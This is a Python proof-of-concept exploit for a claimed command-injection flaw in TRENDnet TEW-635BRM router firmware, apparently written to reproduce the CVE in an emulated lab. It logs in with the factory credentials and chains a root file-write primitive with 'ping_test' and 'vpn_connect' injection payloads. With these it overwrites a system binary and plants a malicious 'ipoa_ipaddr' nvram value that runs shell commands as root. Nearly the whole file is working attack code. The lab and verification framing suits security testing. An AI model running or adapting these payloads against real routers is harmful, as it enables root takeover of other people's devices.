#!/usr/bin/env python3
"""CVE-2026-15481 -- TRENDnet TEW-635BRM 1.00.1C /sbin/rc IPoA command
injection via nvram `ipoa_ipaddr` (CWE-78).

Disassembly (rc 1.00.1C, MIPS BE, base 0x400000):

    start_wan -> (wan_mode == "ipoa") -> start_ipoa @ 0x40a81c
      sprintf(cmd, "/sbin/ifconfig nas%d %s netmask %s",
              port, ipoa_ipaddr, ipoa_netmask);   ; 0x40ab54
      SYSTEM(cmd);                                ; 0x40ab58 -> system()
      ... then SYSTEM("/usr/sbin/rc service restart&")  ; kills the web stack

    The advisory's ipoa_test() path (sprintf "/sbin/ifconfig atm0 %s up") is
    the same unsanitised ipoa_ipaddr sink; in 1.00.1C start_ipoa builds the
    command shown above and passes it to SYSTEM() (system() -> /bin/sh -c).

Trigger: nvram wan_mode=ipoa, ipoa_ipaddr=<inj>, ipoa_netmask/gateway/mode,
then `/sbin/rc wan start <port>`.  `start_multi_wan` first calls
check_wan_status() which runs `/usr/sbin/adslctl info` (via popen) and
requires "Showtime" in the output.

LAB STEPS (all over HTTP with the factory credentials)
------------------------------------------------------
1. no ADSL hardware exists on the emulated board, so the existing
   /usr/sbin/adslctl is overwritten through CVE-2026-151115 (vi_save, root
   file write) with a two-line shell stub that prints `Showtime`.
   (This replaces the binary in the disposable container only; the original
   ELF is not restorable through the echo primitive.)
2. nvram keys are set through the CVE-2026-151117 vpn_connect relay
   (cmd_agent_ap runs system() as root):
       ipoa_ipaddr = 127.0.0.1; /bin/echo <nonce> > /usr/www/p15481_<nonce>.txt; kill -9 $PPID
       wan_mode=ipoa ipoa_netmask=255.255.255.0 ipoa_gateway=127.0.0.1 ipoa_mode=0
   `kill -9 $PPID` stops rc right after the injected command, so rc never
   reaches its trailing `/usr/sbin/rc service restart&` (which would kill
   mini_httpd in this lab).
3. `/sbin/rc wan start 0` is triggered via the ping_test injection.

EVIDENCE CHANNEL
----------------
The injected command writes a fresh random nonce to /usr/www/p15481_<nonce>.txt
(web root), read back over HTTP via GET and compared byte-for-byte; the
control is the same path returning 404 before the trigger and the nvram
values being read back with `nvram get`.  HTTP 200 alone is NOT evidence.
"""
import argparse
import base64
import http.client
import os
import re
import sys
import time
import urllib.parse

USER, PASS = "admin", "password"


def req(host, port, method, path, form=None, timeout=40):
    hdr = "Basic " + base64.b64encode(("%s:%s" % (USER, PASS)).encode()).decode()
    body = urllib.parse.urlencode(form).encode() if form is not None else None
    headers = {"Authorization": hdr}
    if body is not None:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    try:
        c = http.client.HTTPConnection(host, port, timeout=timeout)
        c.request(method, path, body=body, headers=headers)
        r = c.getresponse()
        data = r.read()
        st = r.status
        c.close()
        return st, data
    except Exception as e:
        return 0, ("<request failed: %s>" % e).encode()


def get(host, port, path, retries=4):
    st, body = 0, b""
    for _ in range(retries):
        st, body = req(host, port, "GET", path)
        if st in (200, 404):
            break
        time.sleep(1)
    return st, body


def vi_save(host, port, path, content):
    return req(host, port, "POST", "/setup.cgi", {
        "todo": "vi_save", "next_file": "system_command.htm",
        "savetopath": path, "outlog_Display": content})


def ping_cmd(host, port, cmd):
    """CVE-2026-151117 vector (a): c4_IPAddr '|' injection (short commands)."""
    return req(host, port, "POST", "/setup.cgi", {
        "todo": "ping_test", "this_file": "diag.htm", "next_file": "diagping.htm",
        "c4_IPAddr": "127.0.0.1|" + cmd})


def fifo_cmd(host, port, cmd):
    """CVE-2026-151117 vector (b): vpn_connect -> cmd_agent_ap system()."""
    return req(host, port, "POST", "/setup.cgi", {
        "todo": "vpn_connect", "next_file": "index.htm",
        "policy_name": "x;" + cmd + ";"})


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port")
    a = ap.parse_args()
    m = re.match(r"^http://([^/:]+):(\d+)$", a.target.rstrip("/"))
    if not m:
        print("bad --target, expected http://host:port")
        print("REPRO_VERDICT: FAIL bad --target")
        return 2
    host, port = m.group(1), int(m.group(2))

    nonce = os.urandom(8).hex()
    proof = "/p15481_%s.txt" % nonce
    rows = []
    ok = True

    def check(kind, desc, observed, holds):
        nonlocal ok
        rows.append((kind, desc, str(observed)[:80], bool(holds)))
        if not holds:
            ok = False

    # -- setup ----------------------------------------------------------------
    st, body = get(host, port, "/index.htm")
    check("setup", "authenticated GET /index.htm", "HTTP %d, %d bytes" % (st, len(body)),
          st == 200 and len(body) > 300)

    # -- control: proof absent ------------------------------------------------
    st, _ = get(host, port, proof)
    check("control", "proof file absent before trigger", "HTTP %d" % st, st == 404)

    # -- 1. install Showtime stub into the existing /usr/sbin/adslctl ---------
    stub = "#!/bin/sh\n/bin/echo Showtime\n"
    st, _ = vi_save(host, port, "/usr/sbin/adslctl", stub)
    check("setup", "vi_save wrote adslctl Showtime stub (existing file)",
          "HTTP %d" % st, st == 200)
    probe = "/adslprobe_%s.txt" % nonce
    st, _ = ping_cmd(host, port, "/usr/sbin/adslctl >/usr/www%s" % probe)
    got = b""
    for _ in range(6):
        time.sleep(0.5)
        gs, got = get(host, port, probe)
        if gs == 200:
            break
    check("setup", "adslctl stub prints Showtime (probe read back over HTTP)",
          "HTTP %d %r" % (gs, got[:40]), gs == 200 and b"Showtime" in got)

    # -- 2. plant nvram values (one nvram set per call) ----------------------
    inj_ip = ("127.0.0.1; /bin/echo %s > /usr/www%s; kill -9 $PPID"
              % (nonce, proof))
    for key, val in (
            ("ipoa_ipaddr", inj_ip),
            ("ipoa_netmask", "255.255.255.0"),
            ("ipoa_gateway", "127.0.0.1"),
            ("ipoa_mode", "0"),
            ("wan_mode", "ipoa")):
        st, _ = fifo_cmd(host, port, "/usr/sbin/nvram set '%s=%s'" % (key, val))
        time.sleep(0.7)
        if key == "ipoa_ipaddr":
            set_st = st
    check("exploit", "nvram ipoa_ipaddr/wan_mode/etc set via cmd_agent_ap relay",
          "vpn_connect HTTP %d" % set_st, set_st == 200)

    # read the stored value back through nvram get (probe file)
    cfgp = "/ipoacfg_%s.txt" % nonce
    pin = "/usr/sbin/nvram get ipoa_ipaddr >/usr/www%s" % cfgp
    ping_cmd(host, port, pin)
    time.sleep(1)
    gs, cfg = get(host, port, cfgp)
    check("exploit", "nvram get ipoa_ipaddr returns the injected string",
          "HTTP %d %r" % (gs, cfg[:70]), gs == 200 and nonce.encode() in cfg)

    # -- 3. trigger /sbin/rc wan start 0 --------------------------------------
    st, _ = ping_cmd(host, port, "/sbin/rc wan start 0")
    check("exploit", "trigger: /sbin/rc wan start 0 (via ping_test injection)",
          "HTTP %d" % st, st in (200, 0))

    # -- evidence: nonce written by the injected command in rc's SYSTEM() ----
    got = b""
    for _ in range(10):
        time.sleep(0.7)
        gs, got = get(host, port, proof)
        if gs == 200 and got.strip() == nonce.encode():
            break
    check("exploit", "injected ipoa_ipaddr command executed: nonce read back over HTTP",
          "GET HTTP %d %r" % (gs, got[:40]), gs == 200 and got.strip() == nonce.encode())

    # -- after: web server survived (rc killed before 'service restart') ------
    st, body = get(host, port, "/index.htm")
    check("after", "mini_httpd still serving (rc terminated before service restart)",
          "HTTP %d" % st, st == 200)

    # -- cleanup: restore ipoa/wan nvram keys (adslctl stub left, lab-only) ---
    for key, val in (("wan_mode", "dhcpc"), ("ipoa_ipaddr", ""),
                     ("ipoa_netmask", ""), ("ipoa_gateway", ""), ("ipoa_mode", "0")):
        fifo_cmd(host, port, "/usr/sbin/nvram set '%s=%s'" % (key, val))
        time.sleep(0.4)
    cfgp2 = "/ipoacfg2_%s.txt" % nonce
    ping_cmd(host, port, "/usr/sbin/nvram get wan_mode >/usr/www%s" % cfgp2)
    time.sleep(1)
    gs, cfg2 = get(host, port, cfgp2)
    check("cleanup", "wan_mode restored to dhcpc",
          "HTTP %d %r" % (gs, cfg2[:30]), gs == 200 and b"dhcpc" in cfg2)

    print("%-8s %-62s %-82s %s" % ("kind", "check", "observed", "holds?"))
    print("-" * 170)
    for kind, desc, observed, holds in rows:
        print("%-8s %-62s %-82s %s" % (kind, desc[:62], observed, "YES" if holds else "no"))
    print()
    if ok:
        print("REPRO_VERDICT: PASS nvram ipoa_ipaddr reaches rc start_ipoa SYSTEM() "
              "and runs a command as root (nonce %s read back over HTTP from %s)"
              % (nonce, proof))
        return 0
    print("REPRO_VERDICT: FAIL ipoa command injection not confirmed (see checks above)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
